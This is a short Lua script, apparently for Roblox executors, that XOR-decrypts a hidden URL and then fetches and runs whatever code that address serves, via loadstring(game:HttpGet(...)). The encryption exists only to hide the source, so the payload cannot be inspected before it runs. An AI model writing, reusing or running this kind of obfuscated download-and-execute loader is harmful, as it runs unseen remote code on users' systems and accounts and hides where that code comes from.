local obf_stringchar = string.char
local obf_stringbyte = string.byte
local obf_stringsub = string.sub
local obf_bitlib = bit32 or bit
local obf_XOR = obf_bitlib.bxor
local obf_tableconcat = table.concat
local obf_tableinsert = table.insert

local function decrypt_str(enc_str, key)
    local result = {}
    for i = 1, #enc_str do
        local c = obf_stringbyte(obf_stringsub(enc_str, i, i))
        local k = obf_stringbyte(obf_stringsub(key, 1 + (i % #key), 1 + (i % #key)))
        obf_tableinsert(result, obf_stringchar(obf_XOR(c, k)))
    end
    return obf_tableconcat(result)
end

local encrypted_url = "\183\178\184\175\223\199\153\240\194\202\171\201\177\224\191\178\200\185\197\192\223\179\172\208\186\199\193\225\192\179\205\187\210\176\204\218\186\211\190\204\172\222\195\189\216\184\200\204\188\221\205\203\211\186\204\192\225\177\184\207\197\176\221\194\180\209\183\203\189"
local key = "\126\177\163\187\69\134\219\167"

local loader_url = decrypt_str(encrypted_url, key)

local success, err = pcall(function()
    loadstring(game:HttpGet(loader_url, true))()
end)

if not success then
    warn("Falha ao carregar o loader: "..err)
end
